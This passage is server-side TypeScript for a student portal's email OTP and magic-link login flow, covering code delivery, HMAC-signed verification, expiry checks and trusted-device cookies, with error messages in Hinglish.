      const magicUrl = `${origin}/?authMagic=${encodeURIComponent(magicToken)}`;

      if (!mailConfigured) {
        if (process.env.NODE_ENV !== 'production') {
          await saveStudentDeviceState(resolved.admissionNo, {
            ...state,
            lastOtpSentAt: now,
            otpWindowResetAt: winResetAt,
            otpSentWindowCount: winCount + 1,
          });
          return NextResponse.json({
            ok: true,
            status: 'otp_sent',
            mailConfigured: false,
            maskedEmail: maskEmailAddress(resolved.derivedEmail),
            derivedEmail: resolved.derivedEmail,
            admissionNo: resolved.admissionNo,
            studentName: resolved.user.name,
            challengeToken,
            attemptId,
            activeDevices: activeDevicesSummary,
            maxDevices: MAX_TRUSTED_DEVICES,
            crossDevicePollEnabled: Boolean(getUpstashRestConfig()),
            devPreviewOtp: otpCode,
            devMagicToken: magicToken,
          });
        }
        return NextResponse.json(
          {
            ok: false,
            status: 'mail_not_configured',
            mailConfigured: false,
            maskedEmail: maskEmailAddress(resolved.derivedEmail),
            error:
              `College email (${maskEmailAddress(resolved.derivedEmail)}) par OTP bhejne ke liye server env mein GMAIL_USER + GMAIL_APP_PASSWORD ya BREVO_API_KEY set nahi hai.`,
          },
          { status: 503 }
        );
      }

      const sent = await sendVerificationEmail({
        toEmail: resolved.derivedEmail,
        studentName: resolved.user.name,
        admissionNo: resolved.admissionNo,
        otpCode,
        magicUrl,
      });

      if (!sent.ok) {
        return NextResponse.json(
          {
            ok: false,
            error: `Verification email send nahi ho paayi (${sent.error || sent.provider}). Thodi der baad retry karein.`,
          },
          { status: 502 }
        );
      }

      await saveStudentDeviceState(resolved.admissionNo, {
        ...state,
        lastOtpSentAt: now,
        otpWindowResetAt: winResetAt,
        otpSentWindowCount: winCount + 1,
      });

      after(async () => {
        await recordAndDispatchOtpAudit({
          studentName: resolved.user.name,
          admissionNo: resolved.admissionNo,
          toEmail: resolved.derivedEmail,
          deviceLabel,
          isBoss: resolved.isBoss,
        });
      });

      return NextResponse.json({
        ok: true,
        status: 'otp_sent',
        mailConfigured: true,
        maskedEmail: maskEmailAddress(resolved.derivedEmail),
        admissionNo: resolved.admissionNo,
        studentName: resolved.user.name,
        challengeToken,
        attemptId,
        activeDevices: activeDevicesSummary,
        maxDevices: MAX_TRUSTED_DEVICES,
        crossDevicePollEnabled: Boolean(getUpstashRestConfig()),
      });
    }

    if (action === 'VERIFY_OTP') {
      const challenge = decodeSignedToken<{
        adm?: string;
        isBoss?: boolean;
        attemptId?: string;
        replaceDeviceId?: string;
        otpHash?: string;
        exp?: number;
      }>(body.challengeToken);

      if (!challenge || !challenge.adm || !challenge.otpHash || !challenge.exp) {
        return NextResponse.json({ ok: false, error: 'Verification session invalid hai. Dubara code mangwayein.' }, { status: 400 });
      }
      if (Date.now() > challenge.exp) {
        return NextResponse.json({ ok: false, error: 'Code expire ho gaya hai (10 min limit). Dubara Send Code karein.' }, { status: 400 });
      }
      const submittedOtp = String(body.otp || '').replace(/\s+/g, '');
      if (!/^\d{6}$/.test(submittedOtp)) {
        return NextResponse.json({ ok: false, error: 'Valid 6-digit numeric code daalein.' }, { status: 400 });
      }

      const expectedHash = crypto
        .createHmac('sha256', getSecretKey())
        .update(`${challenge.adm}:${submittedOtp}:${challenge.attemptId}:${challenge.exp}:${challenge.replaceDeviceId || ''}`)
        .digest('hex');

      const a = Buffer.from(expectedHash, 'hex');
      const b = Buffer.from(challenge.otpHash, 'hex');
      if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) {
        return NextResponse.json({ ok: false, error: 'Galat 6-digit code! Apna college email check karke sahi OTP daalein.' }, { status: 401 });
      }

      const resolved = resolveStudentByAdmissionInput(challenge.isBoss ? '14022026b01010274' : challenge.adm);
      if (!resolved) {
        return NextResponse.json({ ok: false, error: 'Student roster entry nahi mili.' }, { status: 404 });
      }

      const reg = await registerVerifiedDeviceSlot({
        admissionNo: resolved.admissionNo,
        ua,
        replaceDeviceId: challenge.replaceDeviceId || undefined,
      });

      const res = NextResponse.json({
        ok: true,
        status: 'verified',
        user: resolved.user,
        isBoss: resolved.isBoss,
        activeDevices: reg.activeDevices,
      });
      if (body.rememberDevice !== false) {
        attachTrustedCookie(res, resolved.admissionNo, resolved.isBoss, reg.deviceId);
      }
      return res;
    }

    if (action === 'VERIFY_MAGIC') {
      const magic = decodeSignedToken<{
        kind?: string;
        adm?: string;
        isBoss?: boolean;
        attemptId?: string;
        replaceDeviceId?: string;
        exp?: number;
      }>(body.magicToken);

      if (!magic || magic.kind !== 'magic' || !magic.adm || !magic.exp) {
        return NextResponse.json({ ok: false, error: 'Ye login link invalid hai. Portal par OTP se verify karein.' }, { status: 400 });
      }
      if (Date.now() > magic.exp) {
        return NextResponse.json({ ok: false, error: 'Ye login link expire ho chuka hai (10 min limit). Portal par naya code bhejein.' }, { status: 400 });
      }

      const resolved = resolveStudentByAdmissionInput(magic.isBoss ? '14022026b01010274' : magic.adm);
      if (!resolved) {
        return NextResponse.json({ ok: false, error: 'Student roster record nahi mila.' }, { status: 404 });
      }

      if (magic.attemptId) {
        await kvSetMagicConfirmed(magic.attemptId);
      }
      const reg = await registerVerifiedDeviceSlot({
        admissionNo: resolved.admissionNo,
        ua,
        replaceDeviceId: magic.replaceDeviceId || undefined,
      });

      const res = NextResponse.json({
        ok: true,
        status: 'verified',
        user: resolved.user,
        isBoss: resolved.isBoss,
        activeDevices: reg.activeDevices,
      });
      if (body.rememberDevice !== false) {
        attachTrustedCookie(res, resolved.admissionNo, resolved.isBoss, reg.deviceId);
      }
      return res;
    }

    if (action === 'CHECK_MAGIC') {
      const challenge = decodeSignedToken<{
        adm?: string;
        isBoss?: boolean;
        attemptId?: string;
        replaceDeviceId?: string;
        exp?: number;
      }>(body.challengeToken);
      if (!challenge || !challenge.adm || !challenge.attemptId || !challenge.exp || Date.now() > challenge.exp) {
        return NextResponse.json({ ok: false, verified: false });
      }
      const confirmed = await kvCheckMagicConfirmed(challenge.attemptId);
      if (!confirmed) {
        return NextResponse.json({ ok: true, verified: false });
      }
      const resolved = resolveStudentByAdmissionInput(challenge.isBoss ? '14022026b01010274' : challenge.adm);
      if (!resolved) {
        return NextResponse.json({ ok: false, verified: false });
      }
      const reg = await registerVerifiedDeviceSlot({
        admissionNo: resolved.admissionNo,
        ua,
        replaceDeviceId: challenge.replaceDeviceId || undefined,
      });
      const res = NextResponse.json({
        ok: true,
        verified: true,
        user: resolved.user,
        isBoss: resolved.isBoss,
        activeDevices: reg.activeDevices,
      });
      if (body.rememberDevice !== false) {
        attachTrustedCookie(res, resolved.admissionNo, resolved.isBoss, reg.deviceId);
      }
      return res;
    }

    return NextResponse.json({ ok: false, error: 'Unknown auth action' }, { status: 400 });
  } catch (err) {
    return NextResponse.json(
      { ok: false, error: err instanceof Error ? err.message : 'Auth service error' },
      { status: 500 }
    );
  }
}
